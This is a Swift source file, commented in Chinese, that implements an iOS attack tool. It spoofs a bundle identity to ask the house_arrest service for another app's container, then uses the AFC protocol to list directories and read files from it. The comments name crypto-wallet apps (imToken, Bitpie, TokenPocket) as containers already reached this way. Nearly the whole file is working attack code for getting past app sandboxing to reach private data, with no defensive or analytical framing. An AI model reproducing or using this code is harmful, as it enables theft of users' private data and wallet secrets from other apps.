import Foundation
import Darwin

/// 伪装 bundle id 路线：向 house_arrest 服务申请别的 App 的容器句柄，
/// 再用 AFC 协议列目录 / 读文件。
///
/// 依据：新濠早期版本（build 50）的 bundle id 就是 com.apple.mobile.MobileHouseArrest，
/// 而他们留在 27.2.1 上的回执显示真实读到了 imToken / Bitpie / TokenPocket 的容器路径，
/// 说明这条路不依赖内核漏洞。
final class HouseArrest {
    static let shared = HouseArrest()

    private let xpc = XPC.shared
    private static let serviceName = "com.apple.mobile.house_arrest"

    // MARK: - VendContainer

    /// 申请目标 bundle 的容器句柄，返回一个 AFC 通道的 fd
    func vendContainer(bundleID: String) -> Int32 {
        guard xpc.available else {
            NSLog("[HA] libxpc 不可用")
            return -1
        }
        guard let conn = xpc.connection(HouseArrest.serviceName) else {
            NSLog("[HA] 连接 %@ 失败", HouseArrest.serviceName)
            return -1
        }
        defer { xpc.drop(conn) }

        guard let msg = xpc.dict() else { return -1 }
        defer { xpc.drop(msg) }
        xpc.setString(msg, "Command", "VendContainer")
        xpc.setString(msg, "Identifier", bundleID)
        xpc.setString(msg, "ClientVersion", "3.0")

        guard let reply = xpc.sendWithReplySync(conn, msg) else {
            NSLog("[HA] VendContainer 无回复")
            return -1
        }
        defer { xpc.drop(reply) }

        let status = xpc.getUInt64(reply, "Status")
        let err = xpc.getString(reply, "Error") ?? "-"
        let fd = xpc.dupFD(reply, "Handle")
        NSLog("[HA] vend %@ status=%llu err=%@ fd=%d", bundleID, status, err, fd)
        return fd
    }

    // MARK: - AFC over fd

    private struct AFC {
        static let magic: [UInt8] = Array("CFA6LPAA".utf8)
        static let opListDir: UInt64 = 3
        static let opGetFileInfo: UInt64 = 10
        static let opRead: UInt64 = 15
        static let opOpen: UInt64 = 13
    }

    private func writeAll(_ fd: Int32, _ data: Data) -> Bool {
        var off = 0
        let bytes = [UInt8](data)
        while off < bytes.count {
            let n = bytes.withUnsafeBytes { buf -> Int in
                guard let base = buf.baseAddress else { return -1 }
                return write(fd, base + off, bytes.count - off)
            }
            if n <= 0 { return false }
            off += n
        }
        return true
    }

    private func readExactly(_ fd: Int32, _ n: Int) -> Data? {
        var out = Data()
        var buf = [UInt8](repeating: 0, count: n)
        while out.count < n {
            let want = n - out.count
            let r = read(fd, &buf, min(want, buf.count))
            if r <= 0 { return nil }
            out.append(buf, count: r)
        }
        return out
    }

    /// 发送一个 AFC 请求，返回响应负载
    private func afcRequest(_ fd: Int32, op: UInt64, payload: Data) -> Data? {
        var pkt = Data()
        pkt.append(contentsOf: AFC.magic)
        pkt.append(littleEndian: op)
        pkt.append(littleEndian: UInt64(payload.count))
        pkt.append(payload)
        guard writeAll(fd, pkt) else { return nil }

        // 读响应头
        guard let head = readExactly(fd, 40) else { return nil }
        let hb = [UInt8](head)
        let magicOK = Array(hb[0..<8]) == AFC.magic
        guard magicOK else {
            NSLog("[AFC] magic 不匹配")
            return nil
        }
        var len: UInt64 = 0
        for i in (32..<40).reversed() {
            len = (len << 8) | UInt64(hb[i])
        }
        if len == 0 { return Data() }
        return readExactly(fd, Int(len))
    }

    /// 列容器里的某个目录
    func listDir(_ fd: Int32, path: String) -> [String] {
        var payload = Data()
        payload.append(contentsOf: Array(path.utf8))
        payload.append(0)
        guard let resp = afcRequest(fd, op: AFC.opListDir, payload: payload) else {
            return []
        }
        // 响应是若干条 entry：u64 len + name + u64 0 + u64 statlen + stat
        var names: [String] = []
        let bytes = [UInt8](resp)
        var i = 0
        while i + 8 <= bytes.count {
            var nameLen: UInt64 = 0
            for k in (0..<8).reversed() { nameLen = (nameLen << 8) | UInt64(bytes[i + k]) }
            i += 8
            if nameLen == 0 || i + Int(nameLen) > bytes.count { break }
            if let s = String(bytes: bytes[i..<i + Int(nameLen)], encoding: .utf8) {
                names.append(s)
            }
            i += Int(nameLen)
            // 跳过 u64 0
            if i + 8 <= bytes.count { i += 8 }
            // 跳过 stat
            if i + 8 <= bytes.count {
                var statLen: UInt64 = 0
                for k in (0..<8).reversed() { statLen = (statLen << 8) | UInt64(bytes[i + k]) }
                i += 8 + Int(statLen)
            }
        }
        return names
    }

    /// 读文件前 N 字节
    func readFile(_ fd: Int32, path: String, limit: Int = 4096) -> Data? {
        // Open
        var open = Data()
        open.append(contentsOf: Array(path.utf8))
        open.append(0)
        open.append(littleEndian: UInt64(1))   // AFC_FOPEN_RDONLY
        guard let r = afcRequest(fd, op: AFC.opOpen, payload: open), r.count >= 8 else { return nil }
        var handle: UInt64 = 0
        let rb = [UInt8](r)
        for k in (0..<8).reversed() { handle = (handle << 8) | UInt64(rb[k]) }
        defer {
            var close = Data()
            for k in 0..<8 { close.append(UInt8((handle >> (8 * UInt64(k))) & 0xff)) }
            _ = afcRequest(fd, op: 20, payload: close)
        }

        var readReq = Data()
        for k in 0..<8 { readReq.append(UInt8((handle >> (8 * UInt64(k))) & 0xff)) }
        for k in 0..<8 { readReq.append(UInt8((UInt64(limit) >> (8 * UInt64(k))) & 0xff)) }
        return afcRequest(fd, op: AFC.opRead, payload: readReq)
    }

    // MARK: - 对外：一次完整的尝试

    /// 尝试读取目标 App 容器的根目录
    func probe(bundleID: String) -> [String: Any] {
        var out: [String: Any] = ["bundle": bundleID]
        let fd = vendContainer(bundleID: bundleID)
        out["fd"] = Int(fd)
        guard fd >= 0 else {
            out["ok"] = false
            out["reason"] = "vend failed"
            return out
        }
        defer { close(fd) }
        let docs = listDir(fd, path: "Documents")
        out["documents"] = docs
        out["count"] = docs.count
        out["ok"] = true
        return out
    }
}

private extension Data {
    mutating func append(littleEndian value: UInt64) {
        for k in 0..<8 {
            append(UInt8((value >> (8 * UInt64(k))) & 0xff))
        }
    }
}
